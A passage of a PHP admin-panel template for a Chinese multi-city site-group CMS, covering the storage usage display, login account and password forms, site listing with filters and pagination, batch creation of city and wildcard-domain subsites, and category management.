            <span style="display:inline-block;padding:6px 14px;border-radius:999px;font-size:13px;font-weight:700;background:#fff7ed;color:#9a3412">发现新版本 v<?php echo h($__upLatest); ?></span>
            <a class="btn btn-primary btn-sm" href="admin.php?page=update">去升级 →</a>
          </div>
          <?php if (!empty($__upManifest['changelog'])): ?>
            <ul style="line-height:1.9;font-size:13.5px;padding-left:20px;margin:0;color:#475569">
              <?php foreach (array_slice((array)$__upManifest['changelog'], 0, 5) as $__it):
                  $__v = is_array($__it) ? (isset($__it['version']) ? $__it['version'] : '') : '';
                  $__note = is_array($__it) ? (isset($__it['note']) ? $__it['note'] : '') : (string)$__it; ?>
                <li><?php if ($__v !== '') echo '<b>v' . h($__v) . '</b> '; echo h($__note); ?></li>
              <?php endforeach; ?>
            </ul>
          <?php endif; ?>
        <?php else: ?>
          <div style="display:flex;align-items:center;gap:14px;flex-wrap:wrap;margin:8px 0">
            <span style="display:inline-block;padding:6px 14px;border-radius:999px;font-size:13px;font-weight:700;background:#ecfdf5;color:#065f46">✓ 已是最新版本 v<?php echo h($__upLatest); ?></span>
            <a class="btn btn-line btn-sm" href="admin.php?page=update">检查更新</a>
          </div>
          <?php if (!empty($__upManifest['changelog'])): ?>
            <ul style="line-height:1.9;font-size:13.5px;padding-left:20px;margin:8px 0 0;color:#64748b">
              <?php foreach (array_slice((array)$__upManifest['changelog'], 0, 3) as $__it):
                  $__v = is_array($__it) ? (isset($__it['version']) ? $__it['version'] : '') : '';
                  $__note = is_array($__it) ? (isset($__it['note']) ? $__it['note'] : '') : (string)$__it; ?>
                <li><?php if ($__v !== '') echo '<b>v' . h($__v) . '</b> '; echo h($__note); ?></li>
              <?php endforeach; ?>
            </ul>
          <?php endif; ?>
        <?php endif; ?>
      </div>
      <?php
      // 存储与数据库占用（仅 dashboard 页计算，目录递归统计略耗资源；v2026.09.22 移到页面最底部）
      $__dirSize = cms_dir_size(__DIR__);
      $__dbSize = 0;
      try { $__dbSize = (float)$pdo->query('SELECT SUM(data_length + index_length) FROM information_schema.tables WHERE table_schema = DATABASE()')->fetchColumn(); } catch (Exception $e) {}
      // 智能探测数据库真实配额：优先按 MySQL 数据目录所在分区的实际容量（独立配额的主机可实测到真实总容量/剩余）
      $__dbTotal = null; $__dbFree = null;
      try {
        $r = $pdo->query("SHOW VARIABLES LIKE 'datadir'")->fetch(PDO::FETCH_ASSOC);
        if (!empty($r['Value'])) {
          $dd = rtrim($r['Value'], '/\\');
          $t = @disk_total_space($dd);
          $f = @disk_free_space($dd);
          if ($t && $f !== false) { $__dbTotal = $t; $__dbFree = $f; }
        }
      } catch (Exception $e) {}
      // 优先采用后台「基本设置」里手动填写的数据库配额（主机未开放容量查询时由用户据控制面板填写），其次才是目录探测
      $__dbQuotaMb = (float)cms_setting('db_quota_mb', '');
      if ($__dbQuotaMb > 0) {
        $__dbTotal = $__dbQuotaMb * 1024 * 1024;
        $__dbFree = max(0, $__dbTotal - $__dbSize);
        $__dbQuotaSrc = '后台设置';
      } elseif ($__dbTotal !== null) {
        $__dbQuotaSrc = 'MySQL 数据目录实测';
      } else {
        $__dbQuotaSrc = '';
      }
      $__dbQuotaKnown = ($__dbTotal !== null);
      $__diskTotal = @disk_total_space(__DIR__);
      $__diskFree = @disk_free_space(__DIR__);
      $__diskUsed = ($__diskTotal && $__diskFree !== false) ? ($__diskTotal - $__diskFree) : 0;
      $__pct = $__diskTotal ? min(100, round($__diskUsed / $__diskTotal * 100, 1)) : 0;
      $__pctColor = $__pct >= 90 ? '#dc2626' : ($__pct >= 75 ? '#f59e0b' : '#2563eb');
      ?>
      <div class="card">
        <h3>存储与数据库占用</h3>
        <div style="display:flex;align-items:center;gap:10px;margin:6px 0 4px">
          <div style="flex:1;height:10px;background:#f1f5f9;border-radius:999px;overflow:hidden">
            <i style="display:block;height:100%;width:<?php echo $__pct; ?>%;background:<?php echo $__pctColor; ?>;border-radius:999px"></i>
          </div>
          <b style="font-size:13px;color:<?php echo $__pctColor; ?>;white-space:nowrap"><?php echo $__pct; ?>%</b>
        </div>
        <table style="width:100%;border-collapse:collapse;font-size:13px;margin-top:8px">
          <?php if ($__diskTotal): ?>
          <tr><td style="padding:6px 0;color:#64748b;width:130px">磁盘空间</td><td style="font-weight:600">总 <?php echo cms_fmt_b($__diskTotal); ?><span style="color:#94a3b8;font-weight:400">　｜　</span>已用 <?php echo cms_fmt_b($__diskUsed); ?><span style="color:#94a3b8;font-weight:400">　｜　</span>剩余 <?php echo ($__diskFree !== false) ? cms_fmt_b($__diskFree) : '不可用'; ?></td></tr>
          <?php endif; ?>
          <tr><td style="padding:6px 0;color:#64748b">网站文件占用</td><td style="font-weight:600"><?php echo cms_fmt_b($__dirSize); ?></td></tr>
          <tr><td style="padding:6px 0;color:#64748b">数据库</td><td style="font-weight:600">总 <?php echo $__dbQuotaKnown ? cms_fmt_b($__dbTotal) : '以主机商配额为准'; ?><span style="color:#94a3b8;font-weight:400">　｜　</span>已用 <?php echo $__dbSize ? cms_fmt_b($__dbSize) : '不可用'; ?><span style="color:#94a3b8;font-weight:400">　｜　</span>剩余 <?php echo $__dbQuotaKnown ? cms_fmt_b($__dbFree) : '以主机商配额为准'; ?><span style="color:#94a3b8;font-weight:400">（<?php echo $__dbQuotaKnown ? ('按' . $__dbQuotaSrc . '统计') : '主机未开放容量查询，可在「基本设置」填写'; ?>）</span></td></tr>
        </table>
        <p class="muted" style="margin-top:10px">磁盘容量为虚拟主机分配的总空间；剩余容量不足 10% 时建议清理旧文章图片或联系主机商扩容。数据库占用含全部表（文章/素材/日志等）。<?php if (!$__dbQuotaKnown): ?>本机数据库为独立配额，PHP 无法读取其容量上限（该数字只在主机商控制面板显示），可在后台「基本设置」填写「数据库配额」后自动计算剩余。<?php endif; ?></p>
      </div>
      <?php
      // v2026.11.11：概览页顺带做一次容量巡检（内部带阈值与冷却，不会重复推送）
      if (function_exists('dk_quota_alert_check')) {
          try { dk_quota_alert_check('disk'); dk_quota_alert_check('db'); } catch (Exception $e) {}
      }
      ?>
    <?php endif; ?>

    <?php if ($page === 'profile'): ?>
      <!-- v2026.09.19：两张卡片并排展示（原来各限宽 520px 纵向堆叠，右侧大片留白不好看）；窄屏自动变一列 -->
      <div class="grid2" style="align-items:start">
      <div class="card">
        <h3>修改登录账号</h3>
        <p class="muted" style="margin:0 0 12px">把后台账号设成与「兜客AI 插件」登录账号一样的手机号，以后只记一套账号密码；插件对接仍用 API Key（与登录密码相互独立）。</p>
        <?php if ($userMsg === 'ok'): ?><div class="alert-ok" style="margin-bottom:14px">登录账号已更新为 <?php echo h($_SESSION['admin_user'] ?? ''); ?>，下次请用新账号登录。</div>
        <?php elseif ($userMsg !== ''): ?><div class="err" style="margin-bottom:14px"><?php echo h($userMsg); ?></div><?php endif; ?>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="change_user" value="1">
          <div class="field"><label class="f">当前账号</label><input type="text" value="<?php echo h($_SESSION['admin_user'] ?? ''); ?>" disabled></div>
          <div class="field"><label class="f">新登录账号（必须是 11 位手机号）</label><input type="text" name="new_user" inputmode="numeric" maxlength="11" placeholder="如 13800138000" required></div>
          <div class="field"><label class="f">当前密码（确认身份）</label><input type="password" name="user_cur_pass" required></div>
          <button class="btn btn-primary" type="submit">保存新账号</button>
        </form>
      </div>
      <div class="card">
        <h3>修改登录密码</h3>
        <?php if ($pwdMsg === 'ok'): ?><div class="alert-ok" style="margin-bottom:14px">密码修改成功，下次用新密码登录。</div>
        <?php elseif ($pwdMsg !== ''): ?><div class="err" style="margin-bottom:14px"><?php echo h($pwdMsg); ?></div><?php endif; ?>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="change_pwd" value="1">
          <div class="field"><label class="f">当前账号</label><input type="text" value="<?php echo h($_SESSION['admin_user'] ?? ''); ?>" disabled></div>
          <div class="field"><label class="f">当前密码</label><input type="password" name="cur_pass" required></div>
          <div class="field"><label class="f">新密码（至少 6 位）</label><input type="password" name="new_pass" required></div>
          <div class="field"><label class="f">确认新密码</label><input type="password" name="rep_pass" required></div>
          <button class="btn btn-primary" type="submit">保存新密码</button>
        </form>
      </div>
      </div><!-- /grid2 -->
    <?php endif; ?>

    <?php if ($page === 'sites'):
        // 站点列表支持关键词搜索（名称/路径名/绑定域名）+ 按级别/父站筛选（v2026.09.19）
        $sfLevel = in_array($_GET['lv'] ?? '', ['main', 'province', 'city', 'district'], true) ? $_GET['lv'] : '';
        $sfParent = isset($_GET['pid']) ? intval($_GET['pid']) : -1;
        $siteWhere = []; $siteArgs = [];
        if ($q !== '') { $siteWhere[] = '(name LIKE ? OR slug LIKE ? OR domain LIKE ?)'; $siteArgs = array_merge($siteArgs, [$ql, $ql, $ql]); }
        if ($sfLevel !== '') { $siteWhere[] = 'level=?'; $siteArgs[] = $sfLevel; }
        if ($sfParent >= 0) { $siteWhere[] = 'parent_id=?'; $siteArgs[] = $sfParent; }
        if ($siteWhere) {
            $st = $pdo->prepare('SELECT id,parent_id,level,name,slug,domain,status,template,vars FROM sites WHERE ' . implode(' AND ', $siteWhere) . ' ORDER BY id');
            $st->execute($siteArgs); $sitesList = $st->fetchAll();
        } else {
            $sitesList = $sites;
        }
        // 筛选态需要带上的查询串（分页/跳页保持筛选）
        $siteQ = ($q !== '' ? '&q=' . urlencode($q) : '')
            . ($sfLevel !== '' ? '&lv=' . urlencode($sfLevel) : '')
            . ($sfParent >= 0 ? '&pid=' . $sfParent : '');
        // 父站候选（仅主站/省级，避免下拉上千项）
        $parentChoices = array_values(array_filter($sites, function ($s) { return in_array($s['level'], ['main', 'province'], true); }));
        $siteTotal = count($sitesList);
        $perRaw = isset($_GET['per']) ? intval($_GET['per']) : 15;
        $sitePer = in_array($perRaw, [15, 50, 100], true) ? $perRaw : 15;
        $sitePages = max(1, (int)ceil($siteTotal / $sitePer));
        $sitePage = max(1, intval($_GET['sp'] ?? 1));
        if ($sitePage > $sitePages) $sitePage = $sitePages;
        $siteOffset = ($sitePage - 1) * $sitePer;
        $pageSites = array_slice($sitesList, $siteOffset, $sitePer);
        $siteFrom = $siteTotal ? $siteOffset + 1 : 0;
        $siteTo = min($siteTotal, $siteOffset + $sitePer);
        // v2026.09.19 性能：不再内联整份站点 JSON（站点多时上百 KB），改为「一键转拼音」时按需 AJAX 拉取
    ?>
      <?php if (isset($_GET['ok'])): ?><div class="alert-ok">站点已保存。</div><?php endif; ?>
      <?php if (isset($_GET['del_ok'])): ?><div class="alert-ok">已删除 <?php echo intval($_GET['del_ok']); ?> 个分站。</div><?php endif; ?>
      <?php if (isset($_GET['slug_ok'])): ?><div class="alert-ok">已把 <?php echo intval($_GET['slug_ok']); ?> 个分站的路径名转换为拼音。</div><?php endif; ?>
      <?php if (isset($_GET['dup_ok'])): ?><div class="alert-ok">已清理 <?php echo intval($_GET['dup_ok']); ?> 条站群重复内容（每组保留一条，子站改为继承主站内容展示）。</div><?php endif; ?>
      <?php if (isset($_GET['names_ok'])): ?><div class="alert-ok">已规范化 <?php echo intval($_GET['names_ok']); ?> 个分站名（如「吉林省 白山市 靖宇县」→「靖宇县」）。</div><?php endif; ?>
      <div class="card">
        <div class="toolbar sticky">
          <h3 style="margin:0">站点列表 <span class="muted" style="font-weight:500">（共 <?php echo $siteTotal; ?> 个）</span></h3>
          <div style="display:flex;gap:10px;flex-wrap:wrap;align-items:center;flex:1 1 320px;min-width:0;justify-content:flex-end">
            <?php echo dk_list_search($q, ['page' => 'sites']); ?>
            <form method="get" style="display:flex;gap:8px;align-items:center;margin:0">
              <input type="hidden" name="page" value="sites">
              <select name="lv" onchange="this.form.submit()" style="width:auto">
                <option value="">全部级别</option>
                <?php foreach (['main' => '主站', 'province' => '省', 'city' => '市', 'district' => '区/县'] as $lk => $ln): ?>
                <option value="<?php echo $lk; ?>" <?php echo $sfLevel === $lk ? 'selected' : ''; ?>><?php echo $ln; ?></option>
                <?php endforeach; ?>
              </select>
              <select name="pid" onchange="this.form.submit()" style="width:auto">
                <option value="">全部父站</option>
                <?php foreach ($parentChoices as $ps): ?>
                <option value="<?php echo intval($ps['id']); ?>" <?php echo $sfParent === intval($ps['id']) ? 'selected' : ''; ?>><?php echo h($ps['name']); ?> (#<?php echo intval($ps['id']); ?>)</option>
                <?php endforeach; ?>
              </select>
              <?php if ($q !== ''): ?><input type="hidden" name="q" value="<?php echo h($q); ?>"><?php endif; ?>
              <?php if ($sfLevel !== '' || $sfParent >= 0): ?><a class="btn btn-line btn-sm" href="admin.php?page=sites">重置筛选</a><?php endif; ?>
            </form>
            <a class="btn btn-primary" href="admin.php?page=sites-add">＋ 新增站点</a>
            <a class="btn btn-line" href="admin.php?cleanup_dup=1&csrf=<?php echo csrf_token(); ?>" onclick="return confirm('确认清理站群重复内容？\n\n会删除「同一篇内容在每个站点各存一份」的历史重复记录，每组只保留一条（优先保留主站那条）。\n子站改为主站内容继承展示，前台显示不受影响。\n建议先备份数据库再执行。')">清理重复内容</a>
            <a class="btn btn-line" href="admin.php?cleanup_names=1&csrf=<?php echo csrf_token(); ?>" onclick="return confirm('确认清理分站名？\n\n会把带空格的站点名（如「吉林省 白山市 靖宇县」）规范化为末级地名（「靖宇县」）。\n标题改用 {{area}} 等变量独立拼接地区，站点名本身不再带省市前缀。\n建议先备份数据库。')">清理分站名</a>
            <button class="btn btn-line" onclick="dkRegenSlugs()">一键转拼音路径名</button>
            <button class="btn btn-danger" onclick="dkBatchDel()">批量删除选中</button>
          </div>
        </div>
        <form method="post" id="delForm"><?php echo csrf_field(); ?>
        <input type="hidden" name="batch_del_sites" value="1">
        <table id="siteTable"><thead><tr><th style="width:40px"><input type="checkbox" onchange="dkSelAll(this)"></th><th>ID</th><th>级别</th><th>名称</th><th>路径名(slug)</th><th>模板</th><th>内容继承</th><th>状态</th><th>操作</th></tr></thead><tbody>
        <?php foreach ($pageSites as $s): ?><tr data-id="<?php echo $s['id']; ?>" data-name="<?php echo h($s['name']); ?>" data-level="<?php echo h($s['level']); ?>">
          <td><?php if ($s['level'] !== 'main'): ?><input type="checkbox" name="ids[]" value="<?php echo $s['id']; ?>"><?php endif; ?></td>
          <td><?php echo $s['id']; ?></td><td><?php echo h($s['level']); ?></td>
          <?php
            // v2026.09.19：站点名旁显示地区站名（如「北京市 北京市 东城区」→ 东城站）
            $dkRn = '';
            if (intval($s['parent_id']) > 0) {
                $__p = preg_split('/[\s　]+/u', trim((string)$s['name']));
                $__last = end($__p);
                if ($__last) $dkRn = preg_replace('/(特别行政区|自治区|自治州|地区|市辖区|市|区|县|省)$/u', '', $__last) . '站';
            }
          ?>
          <td><a href="<?php echo h(cms_site_url($s)); ?>" target="_blank"><?php echo h($s['name']); ?></a>
            <?php if ($dkRn !== ''): ?><span class="badge" style="background:#eef3fd;color:#1e40af;margin-left:6px"><?php echo h($dkRn); ?></span><?php endif; ?></td>
          <td><?php echo h($s['slug']); ?></td><td><?php echo h($TPL_DESC[$s['template']] ?? ($s['template'] ?: 'default')); ?></td>
          <td><?php echo intval($s['inherit'] ?? 1) === 0 ? '<span class="badge draft">独立内容</span>' : '<span class="badge publish">继承父站</span>'; ?></td>
          <td><?php echo $s['status']; ?></td>
          <td class="row-actions">
            <a href="<?php echo h(cms_site_url($s)); ?>" target="_blank" style="font-weight:700">打开站点 ↗</a>
            <a href="admin.php?page=sites-add&edit_site=<?php echo $s['id']; ?>">编辑/换模板</a>
            <?php if ($s['level'] !== 'main'): ?><a href="admin.php?del_site=<?php echo $s['id']; ?>&csrf=<?php echo csrf_token(); ?>" onclick="return confirm('确认删除？')" style="color:#ef4444">删除</a><?php endif; ?></td>
        </tr><?php endforeach; ?>
        </tbody></table>
        </form>
        <?php if ($siteTotal > 0): ?>
        <div class="pager">
          <span class="pager-info">第 <?php echo $siteFrom; ?>-<?php echo $siteTo; ?> 条 / 共 <?php echo $siteTotal; ?> 条</span>
          <span class="pager-ctl">
            每页
            <select onchange="location.href='admin.php?page=sites&per='+this.value+'&sp=1<?php echo h($siteQ); ?>'">
              <?php foreach ([15, 50, 100] as $opt): ?><option value="<?php echo $opt; ?>" <?php echo $sitePer === $opt ? 'selected' : ''; ?>><?php echo $opt; ?></option><?php endforeach; ?>
            </select>
            条
          </span>
          <span class="pager-nav">
            <?php if ($sitePage > 1): ?><a href="admin.php?page=sites&per=<?php echo $sitePer; ?>&sp=<?php echo $sitePage - 1; ?><?php echo h($siteQ); ?>">‹ 上一页</a><?php else: ?><span class="dis">‹ 上一页</span><?php endif; ?>
            <?php
              $winStart = max(1, $sitePage - 2); $winEnd = min($sitePages, $sitePage + 2);
              if ($winStart > 1) echo '<a href="admin.php?page=sites&per='.$sitePer.'&sp=1'.$siteQ.'">1</a>' . ($winStart > 2 ? '<span class="dots">…</span>' : '');
              for ($pi = $winStart; $pi <= $winEnd; $pi++) echo $pi === $sitePage ? '<span class="cur">'.$pi.'</span>' : '<a href="admin.php?page=sites&per='.$sitePer.'&sp='.$pi.$siteQ.'">'.$pi.'</a>';
              if ($winEnd < $sitePages) echo ($winEnd < $sitePages - 1 ? '<span class="dots">…</span>' : '') . '<a href="admin.php?page=sites&per='.$sitePer.'&sp='.$sitePages.$siteQ.'">'.$sitePages.'</a>';
            ?>
            <?php if ($sitePage < $sitePages): ?><a href="admin.php?page=sites&per=<?php echo $sitePer; ?>&sp=<?php echo $sitePage + 1; ?><?php echo h($siteQ); ?>">下一页 ›</a><?php else: ?><span class="dis">下一页 ›</span><?php endif; ?>
          </span>
          <span class="pager-jump">跳至 <input type="number" id="dkJump" min="1" max="<?php echo $sitePages; ?>" value="<?php echo $sitePage; ?>" onchange="dkJumpPage(<?php echo $sitePages; ?>)"> 页</span>
        </div>
        <?php endif; ?>
        <form method="post" id="regenForm" style="display:none"><?php echo csrf_field(); ?>
          <input type="hidden" name="slug_map" id="slugMap"><input type="hidden" name="regen_slugs" value="1">
        </form>
        <script>var DK_SITE_PER = <?php echo $sitePer; ?>; var DK_SITE_Q = <?php echo json_encode($siteQ); ?>;</script>
      </div>
    <?php endif; ?>

    <?php if ($page === 'sites-cities'): ?>
      <?php if (isset($_GET['city_ok'])): ?><div class="alert-ok">已批量创建 <?php echo intval($_GET['city_ok']); ?> 个城市分站。</div><?php endif; ?>
      <div class="card">
        <h3>多城市分站（GEO 批量建站）</h3>
        <p class="muted">点 <b>「📋 从省市县选择」</b>勾选地区，自动填充城市名与<b>拼音路径名</b>（如 运城市 → yuncheng）；也可手工每行填 <code>城市名,拼音路径名</code>。</p>
        <form method="post"><?php echo csrf_field(); ?>
          <div class="grid3">
            <div class="field"><label class="f">上级站点（仅主站 / 省级站可作为父级）</label><select name="parent_id">
              <?php foreach ($sites as $s): if (!in_array($s['level'], ['main', 'province'], true)) continue; ?><option value="<?php echo $s['id']; ?>"><?php echo h($s['name']); ?> (#<?php echo $s['id']; ?>)</option><?php endforeach; ?>
            </select></div>
            <div class="field"><label class="f">分站级别</label><select name="level">
              <option value="province">省 (province)</option>
              <option value="city" selected>市 (city)</option>
              <option value="district">区/县 (district)</option>
            </select></div>
            <div class="field"></div>
          </div>
          <div class="field">
            <label class="f">城市列表（每行一个）</label>
            <div style="margin:6px 0 8px"><button type="button" class="btn btn-primary" style="padding:9px 22px;font-size:14.5px;box-shadow:0 4px 14px rgba(124,58,237,.35)" onclick="dkRegionOpen('dkCities','slug')">📋 从省市县选择（点这里批量选地区）</button></div>
            <textarea class="mono" id="dkCities" name="cities" rows="8" placeholder="运城市,yuncheng&#10;太原市,taiyuan"></textarea></div>
          <button class="btn btn-primary" name="batch_cities" value="1" data-bulk="正在批量创建城市分站…">批量创建分站</button>
        </form>
      </div>
      <?php
        $dkRoot = defined('CMS_ROOT_DOMAIN') ? CMS_ROOT_DOMAIN : '';
        $dkRoot = strtolower(trim($dkRoot ?: (parse_url(cms_config_base_url(), PHP_URL_HOST) ?: ''), '/'));
        if (substr($dkRoot, 0, 4) === 'www.') $dkRoot = substr($dkRoot, 4);
      ?>
      <?php if (isset($_GET['prefix_ok'])): ?><div class="alert-ok">已按前缀创建 <?php echo intval($_GET['prefix_ok']); ?> 个泛域分站<?php $sk = intval($_GET['prefix_skip'] ?? 0); if ($sk > 0): ?>，跳过 <?php echo $sk; ?> 行（前缀为空或已存在）<?php endif; ?>。</div><?php endif; ?>
      <div class="card">
        <h3>按泛域前缀批量建站（泛域名分站）</h3>
        <p class="muted">适用于已配好 <code>*.<?php echo h($dkRoot); ?></code> 泛解析 + 泛域虚拟主机的场景：<b>每行一个前缀</b>，创建后访问 <code>前缀.<?php echo h($dkRoot); ?></code> 会自动命中该分站（分站路径名 slug 即前缀，同时把「绑定域名」写成 <code>前缀.<?php echo h($dkRoot); ?></code>）。<br>格式：<code>前缀</code> 或 <code>前缀,分站名称</code>（省略名称时用前缀本身）。前缀请用<b>英文 / 数字 / 连字符</b>，如 <code>wuhan</code>、<code>hubei-wuhan</code>、<code>aomen</code>。</p>
        <form method="post"><?php echo csrf_field(); ?>
          <div class="grid3">
            <div class="field"><label class="f">上级站点（仅主站 / 省级站可作为父级）</label><select name="p_parent">
              <?php foreach ($sites as $s): if (!in_array($s['level'], ['main', 'province'], true)) continue; ?><option value="<?php echo $s['id']; ?>"><?php echo h($s['name']); ?> (#<?php echo $s['id']; ?>)</option><?php endforeach; ?>
            </select></div>
            <div class="field"><label class="f">分站级别</label><select name="p_level">
              <option value="province">省 (province)</option>
              <option value="city" selected>市 (city)</option>
              <option value="district">区/县 (district)</option>
            </select></div>
            <div class="field"></div>
          </div>
          <div class="field">
            <label class="f">前缀列表（每行一个）</label>
            <textarea class="mono" name="prefixes" rows="8" placeholder="wuhan,武汉&#10;hubei-wuhan,湖北武汉&#10;aomen"></textarea></div>
          <button class="btn btn-primary" name="batch_prefix" value="1" data-bulk="正在按前缀批量建站…">按前缀批量创建</button>
        </form>
      </div>
    <?php endif; ?>

    <?php if ($page === 'sites-add'): ?>
      <div class="card">
        <h3><?php echo $editSite ? '编辑站点' : '新增站点'; ?></h3>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="id" value="<?php echo $editSite['id'] ?? 0; ?>">
          <div class="grid3">
            <div class="field"><label class="f">级别</label><select name="level">
              <?php foreach (['main'=>'主站 (main)','province'=>'省 (province)','city'=>'市 (city)','district'=>'区/县 (district)'] as $lv=>$ln): ?>
              <option value="<?php echo $lv; ?>" <?php echo (!empty($editSite) && $editSite['level']===$lv)?'selected':''; ?>><?php echo $ln; ?></option><?php endforeach; ?></select></div>
            <div class="field"><label class="f">名称</label><input type="text" name="name" value="<?php echo h($editSite['name'] ?? ''); ?>" placeholder="如：运城市 / 兜客AI"></div>
            <?php // v5.28.17：站点英文名称（双语模式 /en 下展示，留空则回退中文站点名）；也可在「设置→一键翻译」批量机翻 ?>
            <div class="field"><label class="f">英文名称 name_en（/en 模式展示，留空回退中文）</label><input type="text" name="name_en" value="<?php echo h($editSite['name_en'] ?? ''); ?>" placeholder="如 Yuncheng / DoukeAI"></div>
            <div class="field"><label class="f">路径名 slug（网址里的英文）</label><input type="text" name="slug" value="<?php echo h($editSite['slug'] ?? ''); ?>" placeholder="如 yuncheng"></div>
          </div>
          <div class="grid2">
            <div class="field"><label class="f">上级站点 ID（0=顶级）</label><input type="text" name="parent_id" value="<?php echo h($editSite['parent_id'] ?? 0); ?>"></div>
            <div class="field"><label class="f">前台模板（换模板在这里改）</label><select name="template">
              <?php foreach ($TPL_DESC as $tp=>$d): ?><option value="<?php echo $tp; ?>" <?php echo (!empty($editSite) && ($editSite['template'] ?? 'default')===$tp)?'selected':''; ?>><?php echo $tp; ?> — <?php echo h($d); ?></option><?php endforeach; ?></select></div>
          </div>
          <div class="field">
            <label class="f">站群内容继承（子站是否共享父站的文章/产品/问答/单页）</label>
            <select name="inherit" style="max-width:420px">
              <option value="1" <?php echo (intval($editSite['inherit'] ?? 1) === 1) ? 'selected' : ''; ?>>继承父站内容（推荐：内容只在父站存一份，本站直接展示，省空间、改一处全站生效）</option>
              <option value="0" <?php echo (intval($editSite['inherit'] ?? 1) === 0) ? 'selected' : ''; ?>>本站独立内容（不使用父站内容，只显示发到本站的内容）</option>
            </select>
            <div class="field-note"><div class="fn-row">说明：城市分站通常选「继承」。内容只需发布到主站，所有继承中的子站都会展示，且标题/正文里的 <code>{{city}}</code> 等地区变量会自动替换成各分站的地区名。</div></div>
          </div>
          <div class="field">
            <label class="f">绑定域名（可选）</label>
            <input type="text" name="domain" value="<?php echo h($editSite['domain'] ?? ''); ?>" placeholder="如 city.example.com 或 wuhan.vdouke.com" style="max-width:420px">
            <div class="field-note">
              <div class="fn-row"><em>① 绑定独立域名</em>填完整域名后，访问该域名即打开本分站（可用任意独立域名，不限根域之下）。</div>
              <div class="fn-row"><em>② 泛域名前缀</em>根域为 <code>vdouke.com</code>、本分站 slug 为 <code>wuhan</code> 时，访问 <code>wuhan.vdouke.com</code> 自动命中本分站；<code>www</code> 与根域本身仍走全局首页。</div>
            </div>
          </div>
          <div class="field">
            <label class="f">GEO 模板变量（文章标题 / 正文里用 <code>{{&#123;变量名&#125;&#125;</code> 调用，前台展示时自动替换成下面配置的值）</label>
            <p class="muted" style="margin:6px 0 10px">内置变量无需配置，直接可用：<code>{{site_name}}</code> 站点名称 ｜ <code>{{province}}</code> 省 ｜ <code>{{city}}</code> 市 ｜ <code>{{district}}</code> 区县 ｜ <code>{{year}}</code> 年份</p>
            <div id="dkVarRows"></div>
            <div style="display:flex;gap:12px;margin-top:8px;align-items:center;flex-wrap:wrap">
              <button type="button" class="btn btn-primary btn-sm" onclick="dkVarAdd()">＋ 添加变量</button>
              <span class="muted" style="font-size:13px">常用变量：城市 / 区县 / 产品 / 电话 / 联系人 / 公司名称 —— 填「变量名 = 值」即可，无需写 JSON</span>
            </div>
            <textarea name="vars" id="dkVarsJson" style="display:none"><?php echo h($editSite['vars'] ?? '{}'); ?></textarea>
          </div>
          <button class="btn btn-primary" name="save_site" value="1">保存</button>
          <a class="btn btn-line" href="admin.php?page=sites">返回列表</a>
        </form>
        <script>
        (function(){
          var box=document.getElementById('dkVarRows'); if(!box) return;
          var init={}; try{ init=JSON.parse(document.getElementById('dkVarsJson').value||'{}')||{}; }catch(e){}
          window.dkVarAdd=function(k,v){
            var row=document.createElement('div');
            row.style.cssText='display:flex;gap:8px;margin-bottom:8px;align-items:center';
            row.innerHTML='<input class="vk" placeholder="变量名（如：城市）" style="width:200px;padding:8px 10px;border:1px solid #cbd5e1;border-radius:8px;font-size:13.5px">'
              +'<span style="color:#94a3b8">=</span>'
              +'<input class="vv" placeholder="值（如：运城市）" style="flex:1;padding:8px 10px;border:1px solid #cbd5e1;border-radius:8px;font-size:13.5px">'
              +'<button type="button" onclick="this.parentNode.remove()" title="删除" style="background:none;border:none;color:#ef4444;cursor:pointer;font-size:18px;line-height:1">×</button>';
            row.querySelector('.vk').value=k||''; row.querySelector('.vv').value=v||'';
            box.appendChild(row);
          };
          for (var k in init) if (Object.prototype.hasOwnProperty.call(init,k)) dkVarAdd(k, init[k]);
          var f=document.querySelector('form');
          if(f) f.addEventListener('submit', function(){
            var o={};
            Array.prototype.forEach.call(box.children, function(r){
              var vk=r.querySelector('.vk'), vv=r.querySelector('.vv');
              if(vk&&vv){ var key=vk.value.trim(); if(key!=='') o[key]=vv.value; }
            });
            document.getElementById('dkVarsJson').value=JSON.stringify(o);
          });
        })();
        </script>
      </div>
    <?php endif; ?>

    <?php if ($page === 'categories'): ?>
      <?php if (isset($_GET['ok'])): ?><div class="alert-ok">栏目已保存。</div><?php endif; ?>
      <div class="card">
        <div class="toolbar"><h3 style="margin:0">导航栏目管理 <span class="muted" style="font-weight:500">（共 <?php echo count($cats); ?> 个）</span></h3>
          <div style="display:flex;gap:10px;flex-wrap:wrap;align-items:center;flex:1 1 320px;min-width:0;justify-content:flex-end">
            <?php echo dk_list_search($q, ['page' => 'categories']); ?>
            <a class="btn btn-primary" href="admin.php?page=cat-add">＋ 新增栏目</a>
          </div></div>
        <form method="post"><?php echo csrf_field(); ?>
        <input type="hidden" name="save_cat_sorts" value="1">
        <table><thead><tr><th>排序</th><th>ID</th><th>站点</th><th>类型</th><th>名称</th><th>路径名(slug)</th><th>内容数</th><th>操作</th></tr></thead><tbody>
        <?php foreach ($cats as $c): ?><tr>
          <td><input type="number" name="sorts[<?php echo $c['id']; ?>]" value="<?php echo intval($c['sort_order'] ?? 0); ?>" style="width:76px" title="数字越小，导航越靠前"></td>
          <td><?php echo $c['id']; ?></td><td><?php echo h($c['site_name']); ?></td>
          <td><span class="badge t-<?php echo h($c['type']); ?>"><?php echo h($c['type']); ?>（<?php echo h(cms_type_label($c['type'])); ?>）</span></td>
          <td><?php echo h($c['name']); ?></td><td><?php echo h($c['slug']); ?></td>
          <td><?php echo intval($catCounts[intval($c['id'])] ?? 0); ?></td>
          <td class="row-actions">
            <a href="<?php echo h(cms_cat_url($c['slug'])); ?>" target="_blank">打开</a>
            <a href="admin.php?page=cat-add&edit_cat=<?php echo $c['id']; ?>">编辑</a>
            <a href="admin.php?del_cat=<?php echo $c['id']; ?>&csrf=<?php echo csrf_token(); ?>" onclick="return confirm('确认删除该栏目？')" style="color:#ef4444">删除</a></td></tr><?php endforeach; ?>
        </tbody></table>
        <div style="margin-top:12px;display:flex;align-items:center;gap:10px">
          <button class="btn btn-primary" name="save_cat_sorts" value="1">保存排序</button>
          <span class="muted">数字越小，前台导航越靠前；相同数字按创建先后排列</span>
        </div>
        </form>
      </div>
    <?php endif; ?>

    <?php if ($page === 'cat-add'): ?>
      <div class="card">
        <h3><?php echo $editCat ? '编辑栏目' : '新增栏目'; ?></h3>
        <form method="post"><?php echo csrf_field(); ?>
